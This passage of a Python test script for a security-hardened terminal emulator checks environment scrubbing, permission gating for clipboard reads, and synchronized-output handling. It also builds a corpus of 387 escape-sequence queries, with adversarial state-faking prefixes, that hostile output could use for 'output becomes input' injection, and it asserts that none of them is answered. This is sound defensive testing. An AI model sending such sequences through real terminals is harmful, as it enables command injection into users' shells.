_lext.has_foreground_program = lambda: False
_lext.apply_line_editing('read-safe')
ok(_lextsent == [], 'a line-editing change in TUI mode re-exports nothing')
_lext.close()


# #93: has_foreground_program / terminate distinguish a LOGIN shell's bare prompt
# (its child IS the shell -> nothing to terminate) from a `-- PROGRAM` tab (its
# child IS the program -- nano, htop -- to terminate). Force "the child is in the
# foreground" (fg pgrp == _pid) and flip _command to read it both ways, so one
# lightweight tab exercises all four branches deterministically.
import os as _os93                                       # noqa: E402
_fgt = SecureTerminal(command='/bin/cat')                # command tab: _command set
# pty.fork() runs the child's setsid() asynchronously; until it completes the
# child briefly shares OUR process group, which terminate's self-kill guard
# (correctly) refuses to signal. A real user never terminates in that microsecond
# window -- wait for the child to settle into its own session before probing.
for _ in range(200):
    try:
        if _os93.getpgid(_fgt._pid) != _os93.getpgrp():
            break
    except OSError:
        break
    pump(10)
_fgt._foreground_pgrp = lambda: _os93.getpgid(_fgt._pid)
ok(_fgt.has_foreground_program(),
   '#93: a `-- PROGRAM` tab whose program is in the foreground is terminable')
_fgt._command = None                                     # read as a login shell at its prompt
ok(not _fgt.has_foreground_program(),
   '#93: a login shell at its bare prompt is not terminable')
ok(not _fgt.terminate_foreground(),
   '#93: terminate is a no-op at a login-shell bare prompt')
_fgt._command = '/bin/cat'                               # a command tab again
ok(_fgt.terminate_foreground(), '#93: terminate acts on a command-tab program')
_fgt.close()

# #93 (ai-review F5): getpgid races the child's death -- if the child exits between
# the enable-poll and the click, terminate_foreground must treat it as gone (no-op),
# not raise ProcessLookupError out of the slot (as has_foreground_program does).
_ogpg93 = _os93.getpgid
_os93.getpgid = lambda _p: (_ for _ in ()).throw(ProcessLookupError())  # type: ignore[assignment]
try:
    _fgd = spawn_live(command='/bin/cat')
    _fgd._command = None
    # keep the REAL live pid: the pid-reuse identity guard (#30) passes, so the getpgid MOCK
    # exercises the true race branch -- getpgid raising AFTER the pid was verified live.
    _fgd._foreground_pgrp = lambda: 424242          # non-None, not our own group
    ok(not _fgd.terminate_foreground(),
       '#93: terminate is a no-op when getpgid races the child death (no exception)')
    _fgd.close()
finally:
    _os93.getpgid = _ogpg93

# --- truecolour / 256-colour rendering (CLI line mode) ------------------------
_tc = SecureTerminal(command='/bin/cat')
eq(_tc._format_for({'fg': '#ff6400', 'bg': None, 'bold': False}).foreground().color().name(),
   '#ff6400', 'CLI renders a 24-bit truecolour fg')
ok(_tc._format_for({'fg': 3, 'bg': None, 'bold': False}).foreground().color().isValid(),
   'CLI still renders a 16-colour palette fg')
ok(_tc._format_for({'fg': '#123456', 'bg': '#123456', 'bold': False})
   .foreground().color().name() != '#123456',
   'the contrast guard forces a readable fg even when a truecolour fg == bg')
# a STRUCTURAL block/half-block glyph keeps BOTH its truecolour fg and bg: the readability
# guard is skipped for it, because its deliberately near-equal fg/bg are the two pixels of a
# colour ramp, not hidden text. Without this a half-block gradient renders banded (bg dropped).
_bfmt = _tc._format_for({'fg': '#c0c0c0', 'bg': '#b4b4b4', 'bold': False}, structural=True)
eq(_bfmt.background().color().name(), '#b4b4b4',
   'a structural glyph keeps its truecolour bg (contrast guard skipped)')
eq(_bfmt.foreground().color().name(), '#c0c0c0',
   'a structural glyph keeps its truecolour fg (contrast guard skipped)')
ok(_tc._format_for({'fg': '#c0c0c0', 'bg': '#b4b4b4', 'bold': False})
   .foreground().color().name() != '#c0c0c0',
   'the contrast guard STILL fires for a non-structural near-equal fg/bg')
_tc.close()
# a child sees COLORTERM=truecolor (we render it faithfully, so we advertise it)
_cte = SecureTerminal(command=['sh', '-c', 'printf C=$COLORTERM,CTEND'])
_cbuf = b''
_cs = _time.monotonic()
_fcntl2.fcntl(_cte._fd, _fcntl2.F_SETFL,
              _fcntl2.fcntl(_cte._fd, _fcntl2.F_GETFL) | os.O_NONBLOCK)
while _time.monotonic() - _cs < 1.5:
    import select as _sel3
    _rr, _selw3, _selx3 = _sel3.select([_cte._fd], [], [], 0.05)
    if _cte._fd in _rr:
        try:
            _ck = os.read(_cte._fd, 4096)
        except OSError:
            break
        if not _ck:
            break
        _cbuf += _ck
        if b'CTEND' in _cbuf:              # distinct terminator, not the C= prefix
            break
_cte.close()
ok(b'C=truecolor' in _cbuf, 'the child gets COLORTERM=truecolor')


# --- child environment scrub (fingerprint vars, LINES/COLUMNS, PAGER default) --
def _child_env_out(cmd, needle, secs=10):
    """Spawn a CLI child running `cmd`, read its raw output until `needle` (bytes)
    or `secs` elapse, return the bytes -- asserts what the child actually inherits.
    The fast path breaks on the needle (or child EOF) immediately; `secs` is only a
    generous upper bound so a SLOW child START under heavy parallel-runner CPU
    contention cannot return truncated output (which would flake the assertion)."""
    import select as _selce
    _t = SecureTerminal(command=cmd)
    _fcntl2.fcntl(_t._fd, _fcntl2.F_SETFL,
                  _fcntl2.fcntl(_t._fd, _fcntl2.F_GETFL) | os.O_NONBLOCK)
    _b = b''
    _s = _time.monotonic()
    while _time.monotonic() - _s < secs:
        _rr, _, _ = _selce.select([_t._fd], [], [], 0.05)
        if _t._fd in _rr:
            try:
                _c = os.read(_t._fd, 4096)
            except OSError:
                break
            if not _c:
                break
            _b += _c
            if needle in _b:
                break
    _t.close()
    return _b


# the fingerprint + stale LINES/COLUMNS group of the shared CHILD_ENV_SCRUB denylist (our
# OWN SECURE_TERMINAL_* vars are handled separately below -- TRANSCRIPT_FILE needs a real
# path). Deriving both groups from CHILD_ENV_SCRUB keeps this in lockstep with the shipped
# list, so a newly scrubbed var is asserted here with no test edit. Preload each with a
# sentinel so any leak is visible in the child's `env`.
_fp_vars = tuple(_v for _v in _S.CHILD_ENV_SCRUB
                 if not _v.startswith('SECURE_TERMINAL_'))
for _fv in _fp_vars:
    os.environ[_fv] = 'leak-' + _fv
# env -0 (NUL-delimited): an env VALUE may contain a newline, so a "\nNAME=" test over
# plain `env` could be forged by another var's value and false-fail a correct scrub; a
# value can never contain NUL, so a leading-\0 + "\0NAME=" test is exact.
_envout = b'\0' + _child_env_out(['sh', '-c', 'env -0; printf ENVEND'], b'ENVEND')
ok(b'ENVEND' in _envout,
   'child env output captured (guards the fingerprint-scrub asserts against a vacuous pass)')
for _fv in _fp_vars:
    ok((b'\0' + _fv.encode() + b'=') not in _envout,
       'child does not inherit scrubbed var ' + _fv)
for _fv in _fp_vars:
    os.environ.pop(_fv, None)
# our OWN app-config vars (screenshot / solid-cursor / transcript modes) are read once
# by the app at construction and are meaningless to a child shell, so they must not ride
# into it, into a host it ssh's into, or into a NESTED secure-terminal (which would
# silently inherit this process's modes). SHOT/SOLID_CURSOR get a non-'1' sentinel so
# setting them cannot flip THIS test process into that mode; TRANSCRIPT_FILE gets a
# throwaway path (the ctor may open it) that is removed afterwards.
import tempfile as _tf_leak
_tfd_leak, _tpath_leak = _tf_leak.mkstemp(prefix='st-transcript-leak-')
os.close(_tfd_leak)
_app_vars = {_k: (_tpath_leak if _k == 'SECURE_TERMINAL_TRANSCRIPT_FILE'
                  else 'leak-not-one')
             for _k in _S.CHILD_ENV_SCRUB if _k.startswith('SECURE_TERMINAL_')}
for _k, _v in _app_vars.items():
    os.environ[_k] = _v
_appout = b'\0' + _child_env_out(['sh', '-c', 'env -0; printf ENVEND'], b'ENVEND')
ok(b'ENVEND' in _appout,
   'child env output captured (guards the scrub asserts against a vacuous pass)')
for _k in _app_vars:
    ok((b'\0' + _k.encode() + b'=') not in _appout,
       'child does not inherit app-config var ' + _k)
for _k in _app_vars:
    os.environ.pop(_k, None)
try:
    os.unlink(_tpath_leak)
except OSError:
    # best-effort: the throwaway transcript path may already be gone -- not a failure
    pass
# PAGER is NOT forced: agent-suitability (a no-op pager) belongs in that
# environment, not baked into secure-terminal -- a human keeps a normal pager.
# A distinct terminator (not the P= prefix) so a split read cannot break early.
os.environ.pop('PAGER', None)
_pgr = _child_env_out(['sh', '-c', 'printf P=$PAGER,PGREND'], b'PGREND')
ok(b'P=,' in _pgr, 'the child does NOT get a forced PAGER (no ambient -> empty)')

# --- synchronized output (DECSET 2026): hold the paint between begin/end ------
_sy = SecureTerminal(command='/bin/cat', tui=True)
_sy._make_screen()
_sy._render_timer.stop()
feed_output(_sy, b'\x1b[?2026h')
ok(_sy._sync_update and not _sy._render_timer.isActive(),
   'DECSET 2026 begin holds the paint (pyte still fed)')
feed_output(_sy, b'half a frame')
ok(_sy._sync_update and not _sy._render_timer.isActive(),
   'the paint stays held during a synchronized update')
feed_output(_sy, b'\x1b[?2026l')
ok(not _sy._sync_update, 'DECSET 2026 end releases the hold')
feed_output(_sy, b'\x1b[?2026h')
_sy._end_sync_update()                     # simulate the watchdog firing
ok(not _sy._sync_update, 'an unclosed synchronized update is bounded (watchdog)')
_sy.close()

# a pending 16ms paint is cancelled when a synchronized update begins (no partial)
_sy2 = SecureTerminal(command='/bin/cat', tui=True)
_sy2._make_screen()
_sy2._render_timer.start(16)               # arm a pending paint
feed_output(_sy2, b'\x1b[?2026h')
ok(_sy2._sync_update and not _sy2._render_timer.isActive(),
   'entering a synchronized update cancels a pending partial paint')
# a ?2026 marker split across two reads is still detected (boundary carry)
_sy2._end_sync_update()
feed_output(_sy2, b'\x1b[?202')            # first half of the begin marker
feed_output(_sy2, b'6h')                   # second half in the next read
ok(_sy2._sync_update, 'a ?2026h begin split across reads is still detected')
feed_output(_sy2, b'\x1b[?2026l')
ok(not _sy2._sync_update, 'and the matching end too')
# a repeated begin while already held must NOT re-arm the watchdog (no indefinite hold)
_starts = []
_sy2._sync_timer.start = lambda *a: _starts.append(1)   # count re-arms
feed_output(_sy2, b'\x1b[?2026h')          # enter -> arm once
feed_output(_sy2, b'\x1b[?2026h')          # repeat while held -> must not re-arm
eq(len(_starts), 1, 'a repeated ?2026h while held does not re-arm the watchdog')
# but an END-then-BEGIN in one read is a NEW frame -> the watchdog IS restarted
feed_output(_sy2, b'\x1b[?2026l\x1b[?2026h')
eq(len(_starts), 2, 'an end-then-begin in one read restarts the watchdog (new frame)')
_sy2.close()

# There is no gated OSC colour-query write-back: no terminal-side signal
# (alt-screen, ICANON) reliably distinguishes a legit query consumer from injection
# at a shell prompt -- a background job or a cat'd file emitting ?1049h defeats any
# such gate. The absolute "output never writes to the pty" closure holds instead;
# every query, colour included, stays unanswered (see the reflection oracle below).

# --- OSC 52 clipboard READ: opt-in, ask-once-per-tab, the ONE write-back -------
_clipboard().setText('clip-secret')


def _clip_read(feature_on, grant):
    c = SecureTerminal(command='/bin/cat', tui=True)
    c.apply_osc('osc_clipboard_read', feature_on)
    _reqs = []
    c.clipboard_read_requested.connect(lambda: _reqs.append(1))
    _sent: list[bytes] = []
    c._write = sink_write(_sent)                # pylint: disable=protected-access
    if grant is not None:
        # A tab that ALREADY carries a persistent decision (allow-always / deny-always)
        # from an earlier dialog: a later read reads _clipboard_read directly, it does
        # not reopen a dialog. grant_clipboard_read ONLY resolves a live 'pending' dialog
        # (a late click on an abandoned one is dropped), so model the standing decision
        # as the persisted state, not a fresh grant.
        c._clipboard_read = bool(grant)
    c._handle_osc(b'\x1b]52;c;?\x07')
    c.close()
    return _reqs, _sent


_rq, _st = _clip_read(False, None)
eq(_st, [], 'OSC 52 read: feature off -> no reply')
eq(len(_rq), 0, 'OSC 52 read: feature off -> no dialog asked')
_rq, _st = _clip_read(True, None)
eq(_st, [], 'OSC 52 read: enabled but tab undecided -> NO reply (only asks once)')
eq(len(_rq), 1, 'OSC 52 read: enabled + undecided -> the ask-once-per-tab dialog is raised')
_rq, _st = _clip_read(True, False)
eq(_st, [], 'OSC 52 read: tab denied -> no reply, no re-ask')
eq(len(_rq), 0, 'OSC 52 read: a denied tab is not re-asked')
_rq, _st = _clip_read(True, True)
ok(len(_st) == 1 and _st[0].startswith(b'\x1b]52;c;'),
   'OSC 52 read: enabled + tab granted -> the clipboard is answered')
import base64 as _b64                                              # noqa: E402
eq(_b64.b64decode(_st[0].split(b';', 2)[2].rstrip(b'\x07')), b'clip-secret',
   'OSC 52 read: the reply carries the clipboard, base64-encoded')
# base64-ONLY: the reply body carries no newline or control byte, so a granted read
# cannot smuggle an injection onto the program's stdin.
import re as _re_clip                                              # noqa: E402
_clipbody = _st[0].split(b';', 2)[2].rstrip(b'\x07')
ok(_re_clip.fullmatch(rb'[A-Za-z0-9+/]*={0,2}', _clipbody) is not None,
   'OSC 52 read: the reply body is base64-only (no control/newline reaches stdin)')
# SIZE-CAPPED: an oversized clipboard is truncated to _OSC_CLIP_MAX before encoding,
# so a granted program cannot pull an unbounded read off the clipboard.
from secure_terminal.terminal import _OSC_CLIP_MAX as _CLIPMAX    # noqa: E402
_clipboard().setText('A' * (_CLIPMAX + 5000))
_rqc, _stc = _clip_read(True, True)
ok(len(_stc) == 1, 'OSC 52 read: an oversized clipboard still yields exactly one reply')
eq(len(_b64.b64decode(_stc[0].split(b';', 2)[2].rstrip(b'\x07'))), _CLIPMAX,
   'OSC 52 read: the clipboard reply is size-capped at _OSC_CLIP_MAX')
_clipboard().setText('clip-secret')       # restore for later readers
# rate-limited: a granted tab cannot be flood-exfiltrated
_cg = SecureTerminal(command='/bin/cat', tui=True)
_cg.apply_osc('osc_clipboard_read', True)
_cg._clipboard_read = True                 # a tab already granted allow-always
_cgs: list[bytes] = []
_cg._write = sink_write(_cgs)
_cg._handle_osc(b'\x1b]52;c;?\x07')
_cg._handle_osc(b'\x1b]52;c;?\x07')
eq(len(_cgs), 1, 'OSC 52 read: two reads in a granted tab -> one reply (rate-limited)')
_cg.close()
# granting a PENDING request answers the query that opened the dialog (codex F1)
_cpr = SecureTerminal(command='/bin/cat', tui=True)
_cpr.apply_osc('osc_clipboard_read', True)
_cps: list[bytes] = []
_cpr._write = sink_write(_cps)
_cpr._handle_osc(b'\x1b]52;c;?\x07')        # -> pending, dialog asked, no reply yet
eq(_cps, [], 'a pending clipboard request sends no reply until the user decides')
_cpr.grant_clipboard_read(_cpr.CLIP_ALLOW_ALWAYS)  # user allows -> the pending query is answered NOW
ok(len(_cps) == 1 and _cps[0].startswith(b'\x1b]52;c;'),
   'granting a pending request answers the query that opened the dialog')
_cpr.close()

# --- OSC 52 read: the four dialog decisions (allow/deny x once/always) ---------
def _clip_term():
    c = SecureTerminal(command='/bin/cat', tui=True)
    c.apply_osc('osc_clipboard_read', True)
    reqs: list[int] = []
    sent: list[bytes] = []
    c.clipboard_read_requested.connect(lambda: reqs.append(1))
    c._write = sink_write(sent)                 # pylint: disable=protected-access
    return c, reqs, sent


def _clip_ask(c):
    c._last_clip_read = 0.0                 # clear the rate-limit gate for the test
    c._handle_osc(b'\x1b]52;c;?\x07')

# allow-once: answers THIS request, but does NOT remember -> the next read re-asks
_co, _cor, _cos = _clip_term()
_clip_ask(_co)
_co.grant_clipboard_read(_co.CLIP_ALLOW_ONCE)
eq(len(_cos), 1, 'OSC 52 read: allow-once answers the pending request')
_clip_ask(_co)
eq(len(_cor), 2, 'OSC 52 read: allow-once does not remember -> the next read re-asks')
_co.close()

# allow-always: answers and remembers -> the next read replies with no new dialog
_ca, _car, _cas = _clip_term()
_clip_ask(_ca)
_ca.grant_clipboard_read(_ca.CLIP_ALLOW_ALWAYS)
_clip_ask(_ca)
eq(len(_car), 1, 'OSC 52 read: allow-always is remembered -> no second dialog')
eq(len(_cas), 2, 'OSC 52 read: allow-always answers subsequent reads directly')
_ca.close()

# deny-once: no reply, and the next read re-asks
_do, _dor, _dos = _clip_term()
_clip_ask(_do)
_do.grant_clipboard_read(_do.CLIP_DENY_ONCE)
eq(_dos, [], 'OSC 52 read: deny-once sends no reply')
_clip_ask(_do)
eq(len(_dor), 2, 'OSC 52 read: deny-once does not remember -> the next read re-asks')
_do.close()

# deny-always: no reply, no re-ask
_da, _dar, _das = _clip_term()
_clip_ask(_da)
_da.grant_clipboard_read(_da.CLIP_DENY_ALWAYS)
_clip_ask(_da)
eq(_das, [], 'OSC 52 read: deny-always sends no reply')
eq(len(_dar), 1, 'OSC 52 read: deny-always is remembered -> no re-ask')
_da.close()

# global always-allow: an undecided tab auto-answers with NO dialog...
_ga, _gar, _gas = _clip_term()
_ga.set_clipboard_read_always(True)
_clip_ask(_ga)
eq(len(_gar), 0, 'OSC 52 read: global always-allow answers WITHOUT a dialog')
ok(len(_gas) == 1 and _gas[0].startswith(b'\x1b]52;c;'),
   'OSC 52 read: global always-allow replies to an undecided tab')
# ...but an explicit per-tab Deny still wins over the global default. Global always-allow
# answers with NO dialog, so no 'pending' is ever raised for grant to resolve -- the
# standing per-tab deny is the persisted state (False), read directly.
_ga._clipboard_read = False
_gas.clear()
_clip_ask(_ga)
eq(_gas, [], 'OSC 52 read: a per-tab Deny wins over global always-allow')
_ga.close()
# CLI-mode notice distinguishes an OSC 52 READ query from a WRITE (shared code 52)
_cn = SecureTerminal(command='/bin/cat')   # CLI mode
_nk = []
_cn.osc_used.connect(lambda k: _nk.append(k))
feed_output(_cn, b'\x1b]52;c;?\x07')       # read query
ok('osc_clipboard_read' in _nk, 'CLI OSC 52 read query is notified as clipboard_read')
_nk.clear()
feed_output(_cn, b'\x1b]52;c;aGk=\x07')    # write
ok('osc_clipboard' in _nk and 'osc_clipboard_read' not in _nk,
   'CLI OSC 52 write is notified as clipboard (write), not read')
_cn.close()

# --- reflection oracle: output must NEVER cause a write to the pty ------------
# The crown-jewel invariant. A crafted file cat'd to the terminal, or hostile
# program output, can emit a capability QUERY (DA/DSR/CPR/XTVERSION/DECRQM/
# XTGETTCAP/DECRQSS/kitty-?u/OSC color+clipboard read/ENQ). A terminal that
# ANSWERS reflects the reply into the foreground program's stdin -- a 20-year
# "output becomes input" injection class. secure-terminal answers NONE of them,
# in either mode, because nothing on the output path writes to the pty. Feed the
# whole battery through the real _on_readable and assert the write-spy stays empty.
def _spec_surface_corpus():
    """The reflection/query spec surface expanded to its real breadth: every
    DISTINCT sequence a terminal could be asked to REPLY to (each a documented
    query, not padding). Covers DA1/DA2/DA3 + DECID, DSR (ANSI + DEC-private),
    DECRQM for the documented ANSI and DEC-private modes, OSC dynamic-colour
    queries for all 256 palette indices + the special colour slots, OSC 52
    clipboard READ per selection, XTGETTCAP for the standard terminfo cap set,
    DECRQSS status-string requests, XTWINOPS report requests, XTVERSION, the kitty
    keyboard query and ENQ. secure-terminal answers NONE of them in either mode."""
    seq = []
    seq += [b'\x1b[c', b'\x1b[0c', b'\x1b[>c', b'\x1b[>0c', b'\x1b[=c',
            b'\x1b[=0c', b'\x1bZ']              # DA1/DA2/DA3 + DECID
    for _n in (5, 6, 15, 25, 26, 53, 55, 56, 62, 63, 75, 85):
        seq.append(b'\x1b[%dn' % _n)           # DSR (ANSI)
        seq.append(b'\x1b[?%dn' % _n)          # DSR (DEC-private)
    for _m in (2, 4, 12, 20):
        seq.append(b'\x1b[%d$p' % _m)          # DECRQM (ANSI modes)
    for _m in (1, 3, 5, 6, 7, 8, 9, 12, 25, 45, 47, 66, 67, 69, 1000, 1001,
               1002, 1003, 1004, 1005, 1006, 1007, 1015, 1016, 1034, 1047,
               1048, 1049, 2004, 2026, 2027, 2031, 9001):
        seq.append(b'\x1b[?%d$p' % _m)         # DECRQM (DEC-private modes)
    for _n in range(256):
        seq.append(b'\x1b]4;%d;?\x07' % _n)    # OSC 4 palette query, every index
    for _n in range(10, 20):
        seq.append(b'\x1b]%d;?\x07' % _n)      # OSC 10-19 special colour slots
    for _sel in (b'c', b'p', b's', b'0', b'7'):
        seq.append(b'\x1b]52;' + _sel + b';?\x07')   # OSC 52 clipboard READ
    for _cap in ('Co', 'RGB', 'TN', 'name', 'bce', 'colors', 'cr', 'kbs', 'kDC',
                 'kEND', 'kHOM', 'kLFT', 'kNXT', 'kPRV', 'kRIT', 'khome', 'kend',
                 'smcup', 'rmcup', 'smkx', 'rmkx', 'Se', 'Ss', 'Cr', 'Cs', 'u6',
                 'u7', 'u8', 'u9'):
        seq.append(b'\x1bP+q' + _cap.encode().hex().encode() + b'\x1b\\')  # XTGETTCAP
    for _s in (b'm', b'r', b's', b'"q', b'"p', b' q', b't', b'$}', b'$~'):
        seq.append(b'\x1bP$q' + _s + b'\x1b\\')      # DECRQSS status-string request
    for _t in (11, 13, 14, 18, 19, 20, 21):
        seq.append(b'\x1b[%dt' % _t)           # XTWINOPS size/position/title reports
    seq += [b'\x1b[>q', b'\x1b[?u', b'\x05']    # XTVERSION, kitty query, ENQ
    return list(dict.fromkeys(seq))            # distinct, order-preserving


_QUERIES = _spec_surface_corpus()


for _label, _mk in (('CLI', lambda: SecureTerminal(command='/bin/cat')),
                    ('TUI', lambda: SecureTerminal(command='/bin/cat', tui=True))):
    _ro = _mk()
    if _label == 'TUI':
        for _k in (f[0] for f in _S.OSC_FEATURES):
            _ro.apply_osc(_k, True)        # even every OSC feature ENABLED must not reply
    _rosent = spy_writes(_ro)
    for _q in _QUERIES:
        feed_output(_ro, _q)
    ok(_rosent == [],
       'reflection oracle (%s): none of the %d spec-surface queries is answered '
       'back to the pty (got %r)' % (_label, len(_QUERIES), _rosent))
    if _label == 'CLI':
        ok(_ro._screen is None,           # pylint: disable=protected-access
           'reflection oracle (CLI): the pyte screen is never instantiated '
           '(no VT state to attack)')
    # Even if pyte itself tried to reply, our screen never wires the channel:
    if _ro._screen is not None:            # pylint: disable=protected-access
        _ro._screen.write_process_input('should-go-nowhere')
        ok(_rosent == [], 'reflection oracle (%s): pyte write_process_input reaches no pty'
           % _label)
    _ro.close()

# lock the corpus size so the "N spec-surface sequences" figure on the site and the
# test cannot silently drift apart (compatibility + ai-review pages cite this count)
ok(len(_QUERIES) == 387,
   'the reflection spec-surface corpus is 387 distinct query sequences (got %d)'
   % len(_QUERIES))

# #2 (data loss): a MULTI-parameter Device-Attributes query (ESC[1;2c) overflowed
# pyte's report_device_attributes(self, mode=0, **kwargs) -- **kwargs absorbs excess
# KEYWORD args but never excess POSITIONAL -- raising TypeError that the _feed_bytes
# guard swallowed by DROPPING the rest of the read chunk. The overflow-tolerant CSI
# wrapper now truncates the extra params (and still answers NOTHING, private or not).
# Kept OUT of _spec_surface_corpus so the cited 387-query count stays stable.
# CANARY: on the pre-fix code (report_device_attributes left unwrapped by the **kwargs
# skip) the TUI feed raises, 'tail*' is dropped, and the survival ok() below fails.
for _lbl, _mk2 in (('CLI', lambda: SecureTerminal(command='/bin/cat')),
                   ('TUI', lambda: SecureTerminal(command='/bin/cat', tui=True))):
    _da = _mk2()
    _dasent = spy_writes(_da)
    feed_output(_da, b'\x1b[1;2ctailC\r\n')       # multi-param primary DA + trailing text
    feed_output(_da, b'\x1b[1;2;3ctailD\r\n')     # 3-param DA
    feed_output(_da, b'\x1b[?1;2ctailP\r\n')      # multi-param PRIVATE DA (must do nothing)
    if _lbl == 'TUI':
        _da._render_tui()                          # pylint: disable=protected-access
    _dadoc = _da.toPlainText()
    ok(_dasent == [],
       'multi-param DA (%s): answers nothing back to the pty (got %r)' % (_lbl, _dasent))
    ok('tailC' in _dadoc and 'tailD' in _dadoc and 'tailP' in _dadoc,
       'multi-param DA (%s): the rest of the chunk is not dropped' % _lbl)
    _da.close()

# --- graphics payloads (sixel DCS, kitty APC, iTerm2 1337): stripped, no reply -
# a cat'd image is a huge DCS/APC/OSC string; CLI shows no image and answers nothing
_gfx = SecureTerminal(command='/bin/cat')
_gfxsent = spy_writes(_gfx)
feed_output(_gfx, b'before\x1bP0;0;0q#0;2;0;0;0#0~~@@vv@@~~$-#1?}}GG}}?-\x1b\\after\n')
feed_output(_gfx, b'k\x1b_Gf=32,s=1,v=1,c=1,r=1;AAAA\x1b\\g\n')   # kitty graphics
feed_output(_gfx, b'i\x1b]1337;File=inline=1:AAAA\x07j\n')        # iTerm2 inline image
_gfxdoc = _gfx.toPlainText()
ok('\x1b' not in _gfxdoc, 'graphics payloads leave no escape byte in the document')
ok('before' in _gfxdoc and 'after' in _gfxdoc,
   'text around a sixel image survives; the image DCS body is dropped')
ok('#0;2' not in _gfxdoc and 'Gf=32' not in _gfxdoc and 'File=inline' not in _gfxdoc,
   'no sixel/kitty/iTerm2 image data is rendered as text')
ok(_gfxsent == [], 'a graphics payload triggers no reply to the pty')
_gfx.close()

# --- mouse-reporting oracle: OUTPUT never fabricates input; only real user events ---
# secure-terminal now IMPLEMENTS mouse reporting (konsole/xterm parity -- see the
# parity block above), so unlike its earlier stance it DOES answer real mouse/focus
# events with ESC[<...M/m reports when the program asked for them. The security
# property that REMAINS -- and the one this oracle guards -- is that a program's
# OUTPUT cannot itself cause a write: enabling every mouse mode writes nothing back,
# and Shift keeps a real event LOCAL. This is the updated terminal-poc-corpus
# 'mouse-tracking-reflection' expectation for this terminal (reporting is a feature;
# the invariant is output-cannot-inject).
from PyQt6.QtGui import QFocusEvent as _QFE            # noqa: E402
_mf = SecureTerminal(command='/bin/cat', tui=True)
_mfsent = spy_writes(_mf)
# Output that enables EVERY mouse mode + the alt screen writes NOTHING back by itself.
feed_output(_mf, b'\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h\x1b[?1004h\x1b[?1049h')
ok(_mfsent == [], 'enabling mouse modes from OUTPUT writes nothing back (no reflection)')
_mflb = Qt.MouseButton.LeftButton
_mfnb = Qt.MouseButton.NoButton
_mfnm = Qt.KeyboardModifier.NoModifier
_mfsh = Qt.KeyboardModifier.ShiftModifier
# A real user press IS reported now (the feature).
_mf.mousePressEvent(QMouseEvent(QEvent.Type.MouseButtonPress, QPointF(9, 9),
                                QPointF(9, 9), _mflb, _mflb, _mfnm))
ok(_mfsent and _mfsent[-1].startswith(b'\x1b[<') and _mfsent[-1].endswith(b'M'),
   'a real user press IS reported to the child (mouse-reporting parity)')
_mf.mouseReleaseEvent(QMouseEvent(QEvent.Type.MouseButtonRelease, QPointF(9, 9),
                                  QPointF(9, 9), _mflb, _mfnb, _mfnm))
# Shift keeps a real event LOCAL -- the override holds, no report reaches the child.
_mfsent.clear()
_mf.mousePressEvent(QMouseEvent(QEvent.Type.MouseButtonPress, QPointF(9, 9),
                                QPointF(9, 9), _mflb, _mflb, _mfsh))
ok(_mfsent == [], 'Shift+press stays local -- no report (the local override holds)')
_mf.mouseReleaseEvent(QMouseEvent(QEvent.Type.MouseButtonRelease, QPointF(9, 9),
                                  QPointF(9, 9), _mflb, _mfnb, _mfsh))
# POSITIVE CONTROL: the spy is wired to the one choke point (_write); a synthetic
# report pushed through it MUST be caught, proving the observations above are real.
_mfsent.clear()
_mf._write(b'\x1b[<0;12;6M')                          # pylint: disable=protected-access
ok(_mfsent == [b'\x1b[<0;12;6M'],
   'positive control: a report through _write is observed (the spy is live)')
_mf.close()

# --- synchronized-output DoS: a never-closed ESC[?2026h must self-release -------
# A program that opens a synchronized update (DECSET private mode 2026) and never
# sends the closing ESC[?2026l would freeze the display forever if the terminal
# held the frame unconditionally. secure-terminal bounds the hold with a 150ms
# watchdog: the frame is painted even when the close never arrives, so output-driven
# DoS cannot wedge the widget. This is the WIDGET-level observable -- the corpus
# denial-of-service oracle measures the Qt-free render() path only, never the
# sync-update hold, which is a live-widget timer.
_sy = SecureTerminal(command='/bin/cat', tui=True)
feed_output(_sy, b'\x1b[?2026h')                 # open a sync update, never close it
feed_output(_sy, b'held-frame-content\n')        # painted only when the hold releases
ok(_sy._sync_update, 'ESC[?2026h opens a synchronized-update hold')      # noqa: protected-access
pump(230)                                        # > the 150ms watchdog bound
ok(not _sy._sync_update,
   'a never-closed synchronized update self-releases within the 150ms watchdog '
   '(no output-driven display freeze)')
ok('held-frame-content' in _sy.toPlainText(),
   'the held frame is painted once the sync watchdog fires')
_sy.close()

# ADVERSARIAL reflection oracle: a hostile file/program does not just emit a
# query -- it can ALSO emit output that tries to OPEN a reply first (fake the
# alternate screen with ESC[?1049h, begin a synchronized update), and the shell
# may be at a readline prompt (pty non-canonical, ICANON off). NONE of these
# output-induced states, alone or combined, may open ANY write-back. This is the
# property that would have caught the alt-screen and raw-mode gate defeats before
# external review: feed every query PREFIXED with each state-faking sequence and
# assert the write-spy stays empty.
import termios as _tio_adv                                         # noqa: E402
_ADV_PREFIXES = [b'', b'\x1b[?1049h', b'\x1b[?1047h', b'\x1b[?47h', b'\x1b[?2026h',
                 b'\x1b[?1049h\x1b[?2026h']
_advx = SecureTerminal(command='/bin/cat', tui=True)
for _k in (f[0] for f in _S.OSC_FEATURES):
    _advx.apply_osc(_k, True)              # every OSC feature enabled
_aa = _tio_adv.tcgetattr(_advx._fd)        # + the readline-prompt case (ICANON off)
_aa[3] &= ~_tio_adv.ICANON
_tio_adv.tcsetattr(_advx._fd, _tio_adv.TCSANOW, _aa)
_advsent = spy_writes(_advx)
for _pfx in _ADV_PREFIXES:
    for _q in _QUERIES:
        feed_output(_advx, _pfx + _q)
ok(_advsent == [],
   'reflection oracle (adversarial): output that fakes alt-screen / sync while at '
   'a readline prompt still elicits ZERO write-back (got %r)' % _advsent[:3])
_advx.close()

# --- bell (BEL) policy --------------------------------------------------------
# A standalone BEL in output rings per the tab's policy (off/audible/visual),
# off by default (BEL from untrusted output is a nuisance surface), and is
# rate-limited so a BEL flood cannot machine-gun it. An OSC-terminating BEL is
# not a bell. The BEL itself stays neutralized in the display either way.
import secure_terminal.terminal as _stmod    # noqa: E402


class _FakeApp:
    def __init__(self):
        self.beeps = 0
        self.alerts = 0

    def beep(self):
        self.beeps += 1

    def alert(self, _win, _msec):
        self.alerts += 1

    def cursorFlashTime(self):               # noqa: N802 (Qt API name)
        return 1000                          # so a cursor blink under the shim works


class _QAppShim:
    _fake = _FakeApp()

    @staticmethod
    def instance():
        return _QAppShim._fake

    @staticmethod
    def styleHints():
        # The blink-cursor code reads QApplication.styleHints().cursorFlashTime();
        # keep the shim complete so replacing QApplication cannot AttributeError.
        return _QAppShim._fake


_be = SecureTerminal(command='/bin/cat')
